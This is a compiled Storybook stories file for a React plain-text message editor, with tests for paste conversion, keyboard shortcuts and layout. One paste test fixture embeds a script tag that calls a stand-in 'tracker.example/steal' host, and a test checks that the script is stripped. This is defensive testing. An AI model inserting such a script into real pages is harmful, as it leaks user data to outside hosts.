import{r as c,j as r}from"./iframe-wrmODriB.js";import{i as X,h as Q,C as z,a as V}from"./rich-text-document--2CS4MVM.js";import{A as $,b as Y,c as G}from"./alert-B-HMsB2R.js";import{B as U}from"./button-C3pL_-zL.js";import{I as J}from"./info-BAo2B1Nr.js";import{X as Z}from"./x-ceSAjDBL.js";import"./preload-helper-PPVm8Dsz.js";import"./cn-9uPUWyqs.js";import"./compose-language-CTDZ-zHM.js";import"./overlay-scope-CbKwjTvH.js";import"./layout-breakpoints-B9fiK4Ag.js";import"./dropdown-menu-qqZqVT7a.js";import"./chevron-right-CpQ_qf9R.js";import"./createLucideIcon-r-G-k1tZ.js";import"./check-C2zXITCu.js";import"./useTimeout-CCzm40A2.js";import"./useRenderElement-j4MJjc1F.js";import"./useOnMount-Cq9AWpC8.js";import"./useButton-4f5BQkbv.js";import"./formatErrorMessage-ChoxhDD1.js";import"./FloatingRootStore-BA21whmY.js";import"./stateAttributesMapping-D--T85Cb.js";import"./index-DRubCVoR.js";import"./reason-parts-_Kal8T7D.js";import"./visuallyHidden-BsIGJQ4u.js";import"./composite-Bm-A_iuB.js";import"./owner-CvMgaIeV.js";import"./DirectionContext-CdUgSuM5.js";import"./useOpenInteractionType-CBpKvQii.js";import"./useValueChanged-BhDj7db-.js";import"./getHighlightReason-5KoF8IGt.js";import"./store-BBjBW6EH.js";import"./getPseudoElementBounds-BW5tcosR.js";import"./useScrollLock-Cejt4QBI.js";import"./CompositeList-CNNy3XjV.js";import"./safePolygon-DBfXBePb.js";import"./CompositeItem-C6HWb6GF.js";import"./useCompositeItem-DZwW_5ck.js";import"./usePopupHandleStore-D8BtvUq6.js";import"./inertValue-BmLeUZ14.js";import"./usePositioner-CW6GjuD9.js";import"./ToolbarRootContext-DT2Fq9n9.js";import"./composite-DDjo2qYd.js";import"./useControlled-DINU6rKk.js";import"./index-BFE4cMjq.js";const ee="Nothing to paste. The copied content was an image, or had no text in it.",j=(t,e)=>{const n=t.selectionStart??t.value.length,o=t.selectionEnd??n;return document.execCommand?.bind(document)?.("insertText",!1,e)?null:{value:t.value.slice(0,n)+e+t.value.slice(o),caret:n+e.length}},I=({value:t,onChange:e,onSubmit:n,initialCaret:o,trailing:l,toolbarHidden:P,lang:g,insertion:d,onInserted:R})=>{const x=c.useRef(null),f=c.useRef(null),S=c.useRef(!1),[H,k]=c.useState(!1),M=c.useRef(void 0);c.useEffect(()=>{if(!d||d.version===M.current)return;M.current=d.version;const a=x.current;if(!a)return;a.focus();const s=j(a,d.text);R?.(d.version),s&&(f.current=s.caret,e(s.value))},[d,e,R]),c.useLayoutEffect(()=>{const a=x.current;if(!a||(a.style.height="auto",a.style.height=`${a.scrollHeight}px`,a.value!==t))return;const s=f.current;s!==null&&(f.current=null,a.setSelectionRange(s,s))},[t]),c.useEffect(()=>{if(!o)return;const a=x.current;if(!a)return;const s=setTimeout(()=>{if(X(a))return;a.focus();const y=o==="start"?0:a.value.length;a.setSelectionRange(y,y)},0);return()=>clearTimeout(s)},[o]);const O=a=>{(a.metaKey||a.ctrlKey)&&a.key.toLowerCase()==="v"&&(S.current=a.shiftKey),n&&(!(a.metaKey||a.ctrlKey)||a.key!=="Enter"||(a.preventDefault(),n()))},K=a=>{const s=a.clipboardData;if(!s)return;const y=a.currentTarget;a.preventDefault();const W=S.current;S.current=!1;const F=s.getData("text/plain"),q=W?"":s.getData("text/html"),L=(q?Q(q):"")||F;if(L===""){k(!0);return}k(!1);const A=j(y,L);A&&(f.current=A.caret,e(A.value))};return r.jsxs("div",{className:"flex shrink-0 grow flex-col",children:[r.jsx("div",{hidden:P,className:"sticky top-0 z-10 border-b border-border bg-background",children:r.jsxs("div",{className:"flex items-center gap-2 px-3 py-1",children:[r.jsx("span",{className:"min-w-0 truncate py-2 text-xs text-muted-foreground",children:"Markdown"}),l&&r.jsx("div",{className:"ml-auto flex shrink-0 items-center gap-1",children:l})]})}),H&&r.jsxs($,{role:"status",className:"mx-3 mt-2 w-auto",children:[r.jsx(J,{"aria-hidden":"true"}),r.jsx(Y,{children:ee}),r.jsx(G,{children:r.jsx(U,{size:"icon-sm",variant:"ghost","aria-label":"Dismiss",onClick:()=>k(!1),children:r.jsx(Z,{})})})]}),r.jsx("textarea",{ref:x,value:t,onChange:a=>e(a.target.value),onKeyDown:O,onPaste:K,lang:g,"aria-label":"Message body",placeholder:"Write your message…","data-testid":"compose-body-plain",spellCheck:!0,className:"w-full shrink-0 grow resize-none whitespace-pre-wrap break-words bg-background px-3 py-2 font-mono text-sm text-foreground outline-none placeholder:text-faint"})]})};I.__docgenInfo={description:`The plain writing surface. A textarea, not a configuration of the rich
editor: it shows the exact characters that will be sent and gets the
platform's keyboard, IME, autocorrect, spellcheck and selection for free.`,methods:[],displayName:"PlainTextEditor",props:{value:{required:!0,tsType:{name:"string"},description:""},onChange:{required:!0,tsType:{name:"signature",type:"function",raw:"(text: string) => void",signature:{arguments:[{type:{name:"string"},name:"text"}],return:{name:"void"}}},description:""},onSubmit:{required:!1,tsType:{name:"signature",type:"function",raw:"() => void",signature:{arguments:[],return:{name:"void"}}},description:""},initialCaret:{required:!1,tsType:{name:"union",raw:'"start" | "end"',elements:[{name:"literal",value:'"start"'},{name:"literal",value:'"end"'}]},description:`Where the caret lands when the surface takes focus on mount. Absent, it
does not take focus.`},insertion:{required:!1,tsType:{name:"ComposeInsertion"},description:""},onInserted:{required:!1,tsType:{name:"signature",type:"function",raw:"(version: number) => void",signature:{arguments:[{type:{name:"number"},name:"version"}],return:{name:"void"}}},description:""},trailing:{required:!1,tsType:{name:"ReactNode"},description:"Pinned to the right of the toolbar strip. The mode toggle rides here."},toolbarHidden:{required:!1,tsType:{name:"boolean"},description:"The strip is folded away; the composer's action bar brings it back."},lang:{required:!1,tsType:{name:"string"},description:`BCP 47 tag of the language the message is being written in. Firefox picks
a dictionary from it among the ones the user installed; Chrome and Safari
ignore it. Every screen reader picks a voice from it.`}}};const{expect:i,fn:te,userEvent:N}=__STORYBOOK_MODULE_TEST__,D=["| Region | Total |","| --- | --- |","| EMEA | 412 |","| Americas | 388 |"].join(`
`),_=['<meta charset="utf-8">',"<style>.hdr{color:#c00}</style>",'<h2 class="hdr" style="color:#c00">Quarterly numbers</h2>',"<p>Highlights <strong>this quarter</strong>:</p>","<table><thead><tr><th>Region</th><th>Total</th></tr></thead>","<tbody><tr><td>EMEA</td><td>412</td></tr></tbody></table>",'<script>fetch("https://tracker.example/steal")<\/script>'].join(""),B="Quarterly numbers Highlights this quarter:",ae=({initial:t="",onSubmit:e})=>{const[n,o]=c.useState(t),[l,P]=c.useState("plain"),[g,d]=c.useState("nl");return r.jsx(I,{value:n,onChange:o,onSubmit:e,lang:g,trailing:r.jsxs(r.Fragment,{children:[r.jsx(z,{language:g,languages:["nl","en","de"],source:"detected",onSelect:d}),r.jsx(V,{mode:l,onToggle:()=>P(l==="plain"?"rich":"plain")})]})})},$e={title:"Text editing/PlainTextEditor",component:ae,parameters:{layout:"centered"},decorators:[t=>r.jsx("div",{"data-testid":"body-area",className:"flex h-[420px] w-[640px] flex-col overflow-auto rounded-md border border-border bg-background",children:r.jsx(t,{})})]},C=async(t,e)=>{const n=t.querySelector("[data-testid=compose-body-plain]");if(!n)throw new Error("the plain surface is not mounted");n.focus();const o=new DataTransfer;return e.html!==void 0&&o.setData("text/html",e.html),e.text!==void 0&&o.setData("text/plain",e.text),n.dispatchEvent(new ClipboardEvent("paste",{bubbles:!0,cancelable:!0,clipboardData:o})),n},w={name:"Empty"},b={name:"A written note",args:{initial:`Thanks — that works for me.

I'll send the deck tomorrow morning, before the standup.`}},m={name:"Holding a pasted pipe table",args:{initial:`Numbers for the quarter:

${D}
`}},E={name:"Pasting a web page",play:async({canvasElement:t})=>{const e=await C(t,{html:_,text:B});await i(e.value).toContain("## Quarterly numbers"),await i(e.value).toContain("| EMEA | 412 |"),await i(e.value).not.toContain("<script"),await i(e.value).not.toContain("style=")}},v={name:"Pasting a clipboard with no HTML",play:async({canvasElement:t})=>{const e=await C(t,{text:"Ship it on Friday."});await i(e.value).toBe("Ship it on Friday.")}},p={name:"Ctrl+Shift+V takes the text flavour",play:async({canvasElement:t})=>{const e=t.querySelector("[data-testid=compose-body-plain]");if(!e)throw new Error("the plain surface is not mounted");e.focus(),e.dispatchEvent(new KeyboardEvent("keydown",{bubbles:!0,cancelable:!0,key:"v",ctrlKey:!0,shiftKey:!0})),await C(t,{html:_,text:B}),await i(e.value).toBe(B),await i(e.value).not.toContain("|")}},u={name:"Pasting an image on its own",play:async({canvasElement:t})=>{const e=await C(t,{html:'<img src="https://example.com/cat.png">',text:""});await i(e.value).toBe(""),await i(t.textContent).toContain("Nothing to paste. The copied content was an image, or had no text in it.")}},T={name:"Cmd+Enter sends",args:{initial:"Ready to go.",onSubmit:te()},play:async({args:t,canvasElement:e})=>{const n=e.querySelector("[data-testid=compose-body-plain]");if(!n)throw new Error("the plain surface is not mounted");await N.click(n),await N.keyboard("{Meta>}{Enter}{/Meta}"),await i(t.onSubmit).toHaveBeenCalled()}},h={name:"At 390",args:{initial:D},decorators:[t=>r.jsx("div",{className:"flex h-[420px] w-[390px] flex-col overflow-auto rounded-md border border-border bg-background",children:r.jsx(t,{})})],play:async({canvasElement:t})=>{const e=t.querySelector("[data-testid=compose-mode-toggle]"),n=t.firstElementChild;if(!e||!n)throw new Error("the toolbar is not mounted");const o=e.getBoundingClientRect(),l=n.getBoundingClientRect();await i(o.right).toBeLessThanOrEqual(l.right+1),await i(e).toHaveAttribute("aria-pressed","true")}};w.parameters={...w.parameters,docs:{...w.parameters?.docs,source:{originalSource:`{
  name: "Empty"
}`,...w.parameters?.docs?.source}}};b.parameters={...b.parameters,docs:{...b.parameters?.docs,source:{originalSource:`{
  name: "A written note",
  args: {
    initial: "Thanks — that works for me.\\n\\nI'll send the deck tomorrow morning, before the standup."
  }
}`,...b.parameters?.docs?.source}}};m.parameters={...m.parameters,docs:{...m.parameters?.docs,source:{originalSource:`{
  name: "Holding a pasted pipe table",
  args: {
    initial: \`Numbers for the quarter:\\n\\n\${PIPE_TABLE}\\n\`
  }
}`,...m.parameters?.docs?.source},description:{story:"Monospace with no soft wrap, so the columns line up as a table.",...m.parameters?.docs?.description}}};E.parameters={...E.parameters,docs:{...E.parameters?.docs,source:{originalSource:`{
  name: "Pasting a web page",
  play: async ({
    canvasElement
  }) => {
    const textarea = await dispatchPaste(canvasElement, {
      html: CLIPBOARD_HTML,
      text: CLIPBOARD_TEXT
    });
    await expect(textarea.value).toContain("## Quarterly numbers");
    await expect(textarea.value).toContain("| EMEA | 412 |");
    await expect(textarea.value).not.toContain("<script");
    await expect(textarea.value).not.toContain("style=");
  }
}`,...E.parameters?.docs?.source}}};v.parameters={...v.parameters,docs:{...v.parameters?.docs,source:{originalSource:`{
  name: "Pasting a clipboard with no HTML",
  play: async ({
    canvasElement
  }) => {
    const textarea = await dispatchPaste(canvasElement, {
      text: "Ship it on Friday."
    });
    await expect(textarea.value).toBe("Ship it on Friday.");
  }
}`,...v.parameters?.docs?.source}}};p.parameters={...p.parameters,docs:{...p.parameters?.docs,source:{originalSource:`{
  name: "Ctrl+Shift+V takes the text flavour",
  play: async ({
    canvasElement
  }) => {
    const textarea = canvasElement.querySelector<HTMLTextAreaElement>("[data-testid=compose-body-plain]");
    if (!textarea) throw new Error("the plain surface is not mounted");
    textarea.focus();
    textarea.dispatchEvent(new KeyboardEvent("keydown", {
      bubbles: true,
      cancelable: true,
      key: "v",
      ctrlKey: true,
      shiftKey: true
    }));
    await dispatchPaste(canvasElement, {
      html: CLIPBOARD_HTML,
      text: CLIPBOARD_TEXT
    });
    await expect(textarea.value).toBe(CLIPBOARD_TEXT);
    await expect(textarea.value).not.toContain("|");
  }
}`,...p.parameters?.docs?.source},description:{story:"`Ctrl+Shift+V` takes the text flavour, matching Gmail and Apple Mail.",...p.parameters?.docs?.description}}};u.parameters={...u.parameters,docs:{...u.parameters?.docs,source:{originalSource:`{
  name: "Pasting an image on its own",
  play: async ({
    canvasElement
  }) => {
    const textarea = await dispatchPaste(canvasElement, {
      html: '<img src="https://example.com/cat.png">',
      text: ""
    });
    await expect(textarea.value).toBe("");
    await expect(canvasElement.textContent).toContain("Nothing to paste. The copied content was an image, or had no text in it.");
  }
}`,...u.parameters?.docs?.source},description:{story:`The one paste that gets a notice is the one that inserts nothing. A paste with
no visible result is the dead button the repo's error rule forbids.`,...u.parameters?.docs?.description}}};T.parameters={...T.parameters,docs:{...T.parameters?.docs,source:{originalSource:`{
  name: "Cmd+Enter sends",
  args: {
    initial: "Ready to go.",
    onSubmit: fn()
  },
  play: async ({
    args,
    canvasElement
  }) => {
    const textarea = canvasElement.querySelector<HTMLTextAreaElement>("[data-testid=compose-body-plain]");
    if (!textarea) throw new Error("the plain surface is not mounted");
    await userEvent.click(textarea);
    await userEvent.keyboard("{Meta>}{Enter}{/Meta}");
    await expect(args.onSubmit).toHaveBeenCalled();
  }
}`,...T.parameters?.docs?.source}}};h.parameters={...h.parameters,docs:{...h.parameters?.docs,source:{originalSource:`{
  name: "At 390",
  args: {
    initial: PIPE_TABLE
  },
  decorators: [Story => <div className="flex h-[420px] w-[390px] flex-col overflow-auto rounded-md border border-border bg-background">
                <Story />
            </div>],
  play: async ({
    canvasElement
  }) => {
    const toggle = canvasElement.querySelector<HTMLElement>("[data-testid=compose-mode-toggle]");
    const frame = canvasElement.firstElementChild;
    if (!toggle || !frame) throw new Error("the toolbar is not mounted");
    const toggleBox = toggle.getBoundingClientRect();
    const frameBox = frame.getBoundingClientRect();
    await expect(toggleBox.right).toBeLessThanOrEqual(frameBox.right + 1);
    await expect(toggle).toHaveAttribute("aria-pressed", "true");
  }
}`,...h.parameters?.docs?.source},description:{story:`At 390 the toggle stays reachable: the label is the last element in the
toolbar's DOM and is pinned outside anything that scrolls.`,...h.parameters?.docs?.description}}};const Ye=["Empty","WrittenNote","PastedTable","PasteHtml","PasteTextOnly","PastePlainRequested","PasteWithNothingInIt","CommandEnterSends","Narrow"];export{T as CommandEnterSends,w as Empty,h as Narrow,E as PasteHtml,p as PastePlainRequested,v as PasteTextOnly,u as PasteWithNothingInIt,m as PastedTable,b as WrittenNote,Ye as __namedExportsOrder,$e as default};
